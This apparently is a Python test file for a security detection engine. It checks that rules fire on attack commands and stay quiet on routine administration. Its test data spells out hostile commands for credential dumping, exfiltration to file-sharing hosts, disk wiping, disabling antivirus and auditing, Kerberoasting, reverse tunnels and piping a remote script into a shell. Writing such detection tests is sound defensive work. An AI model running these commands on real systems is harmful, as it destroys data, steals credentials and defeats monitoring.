"""H4 part 2c: detection content closing ATT&CK gaps - each rule fires on attack commands and stays quiet on
everyday administration, on Linux and Windows, also when the command is hidden in PowerShell -EncodedCommand."""
import base64

import pytest

from backend.detections import engine
from backend.detections.rules import CONTENT_RULES, DEFAULT_GROUPING, RULES
from backend.detections.sequence import FOLLOW_UP_RULES


def _process(command, name="bash", parent="sshd"):
    return {"payload": {"category": "process", "activity": "process_started", "extensions": {"source_fields": {
        "process.command_line": command, "process.name": name, "process.parent.name": parent,
        "process.executable": f"/usr/bin/{name}"}}}}


def _fired(context):
    return {rule.rule_id for rule in RULES if engine.evaluate(rule, context)[0]}


CONTENT_IDS = {rule.rule_id for rule in CONTENT_RULES}

ATTACKS = {
    "drl_sentinel_recon_commands": [
        "whoami /priv", "whoami.exe /all", 'net group "domain admins" /domain', "net user /domain",
        "net localgroup administrators", "nltest /dclist:corp.example", "nltest.exe /domain_trusts",
        "dsquery user -limit 0", "SharpHound.exe -c All", "Get-ADUser -Filter *", "net view /all"],
    "drl_sentinel_archive_with_password": [
        "7z a -pS3cret loot.7z C:\\Users\\Public\\docs", "rar a -hpS3cret loot.rar /home/alice/docs",
        "zip -P S3cret loot.zip /etc/passwd", "zip -e loot.zip secrets.txt"],
    "drl_sentinel_exfil_tool": [
        "rclone copy C:\\Shares\\Finance remote:loot", "rclone.exe sync /srv/data mega:backup",
        "curl -T loot.zip https://transfer.sh/loot.zip", "curl -F file=@/tmp/loot.zip https://file.io",
        "mega-put loot.7z /exfil"],
    "drl_sentinel_security_tool_stopped": [
        "sc stop WinDefend", 'sc config "Sysmon64" start= disabled', "net stop eventlog",
        "Stop-Service -Name WinDefend -Force", "Set-MpPreference -DisableRealtimeMonitoring $true",
        "systemctl stop auditd", "systemctl disable sentinel-suricata", "auditctl -e 0", "ufw disable",
        "netsh advfirewall set allprofiles state off"],
    "drl_sentinel_data_destruction": [
        "cipher /w:C:\\", "sdelete64.exe -accepteula -s C:\\Users", "shred -n 3 -z /dev/sda", "rm -rf --no-preserve-root /",
        "rm -rf /*", "dd if=/dev/zero of=/dev/sda bs=1M"],
    "drl_sentinel_autostart_created": [
        'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v upd /d C:\\Users\\Public\\x.exe',
        "reg.exe add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce /v a /d b",
        "New-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name x -Value y",
        "(crontab -l; echo '* * * * * /tmp/.x') | crontab -", "echo '* * * * * root /tmp/x' >> /etc/crontab",
        "cat x.service > /etc/systemd/system/updater.service", "systemctl enable /tmp/evil.service"],
    "drl_sentinel_credential_theft": [
        "cat /etc/shadow", "cp /etc/shadow /tmp/s", "unshadow passwd shadow > hashes", "python3 lazagne.py all",
        "./mimipenguin.sh", "findstr /si password *.xml *.ini *.txt",
        'copy "C:\\Users\\bob\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data" C:\\Users\\Public\\ld',
        "vaultcmd /listcreds:\"Windows Credentials\""],
    "drl_sentinel_kerberos_attack": [
        "Rubeus.exe kerberoast /outfile:hashes.txt", "rubeus asreproast /format:hashcat", "Invoke-Kerberoast -OutputFormat Hashcat",
        "GetUserSPNs.py corp.local/bob -request", "GetNPUsers.py corp.local/ -usersfile users.txt", "setspn -Q */*"],
    "drl_sentinel_privesc_enumeration": [
        "find / -perm -4000 -type f 2>/dev/null", "find / -perm -u=s -type f", "getcap -r / 2>/dev/null",
        "curl -sL https://example.net/linpeas.sh | sh", "./pspy64", "winPEASx64.exe", "sudo -l"],
    "drl_sentinel_tunnel": [
        "ssh -R 8080:127.0.0.1:80 user@203.0.113.66", "ssh -fND 1080 user@203.0.113.66", "chisel client 203.0.113.66:8000 R:socks",
        "ngrok tcp 3389", "plink.exe -R 3389:127.0.0.1:3389 user@203.0.113.66"],
    "drl_sentinel_wmi_process_create": [
        "wmic process call create \"cmd /c whoami > C:\\out.txt\"", "wmic /node:10.0.0.5 process call create calc.exe",
        "Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList notepad.exe",
        "Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='calc'}"],
}

BENIGN = [
    "whoami", "net use", "ipconfig /all", "ls -la /etc", "cat /etc/passwd", "cat /etc/hostname", "grep root /etc/group",
    "7z x archive.7z", "zip -r backup.zip /srv/www", "tar czf backup.tgz /etc", "rar x a.rar",
    "rclone ls remote:", "curl -s https://example.com/api/status", "curl -o file.zip https://example.com/file.zip",
    "sc query WinDefend", "systemctl status auditd", "systemctl restart nginx", "systemctl stop nginx", "ufw status",
    "Get-MpPreference", "rm -rf ./build", "rm -rf /tmp/build-cache", "shred notes.txt", "dd if=disk.img of=/dev/null",
    "reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "crontab -l", "systemctl enable nginx",
    "findstr error app.log", "ssh user@10.0.0.5", "ssh -p 2222 user@host", "scp file user@host:", "wmic os get caption",
    "Get-WmiObject Win32_Process", "find /var/log -name '*.log'", "sudo apt update", "net user bob",
]


@pytest.mark.parametrize("rule_id,command", [(rule_id, c) for rule_id, commands in ATTACKS.items() for c in commands])
def test_attack_commands_fire_their_rule(rule_id, command):
    assert rule_id in _fired(_process(command)), command


@pytest.mark.parametrize("command", BENIGN)
def test_everyday_commands_stay_quiet(command):
    assert not (_fired(_process(command)) & CONTENT_IDS), (command, _fired(_process(command)) & CONTENT_IDS)


@pytest.mark.parametrize("hidden", ["Set-MpPreference -DisableRealtimeMonitoring $true", "rclone copy C:\\data remote:x",
                                    "whoami /priv", "Invoke-Kerberoast"])
def test_commands_hidden_in_encoded_powershell(hidden):
    command = "powershell.exe -NoProfile -EncodedCommand " + base64.b64encode(hidden.encode("utf-16-le")).decode()
    assert _fired(_process(command, name="powershell.exe")) & CONTENT_IDS


@pytest.mark.parametrize("parent,child,fires", [
    ("w3wp.exe", "cmd.exe", True), ("apache2", "sh", True), ("nginx", "bash", True), ("php-fpm8.2", "whoami", True),
    ("httpd", "python3", True), ("explorer.exe", "cmd.exe", False), ("sshd", "bash", False), ("nginx", "nginx", False),
    ("java", "sh", False)])  # build servers (Jenkins on java) start shells all the time
def test_web_server_starting_a_shell(parent, child, fires):
    assert ("drl_sentinel_webshell_spawn" in _fired(_process("x", name=child, parent=parent))) is fires


@pytest.mark.parametrize("logon_type,fires", [(9, True), (2, False), (3, False), (10, False)])
def test_alternate_credentials_logon(logon_type, fires):
    context = {"payload": {"category": "authentication", "outcome": "success",
                           "extensions": {"source_fields": {"winlog.logon.type": logon_type, "user.name": "bob"}}}}
    assert ("drl_sentinel_alternate_credentials_logon" in _fired(context)) is fires


def test_every_content_rule_is_tested_mapped_grouped_and_part_of_attack_stories():
    tested = set(ATTACKS) | {"drl_sentinel_webshell_spawn", "drl_sentinel_alternate_credentials_logon"}
    assert tested == CONTENT_IDS
    for rule in CONTENT_RULES:
        assert rule.mitre and DEFAULT_GROUPING[rule.rule_id] == (("host.name", "user.name"), 300)
    assert CONTENT_IDS - {"drl_sentinel_alternate_credentials_logon"} <= FOLLOW_UP_RULES
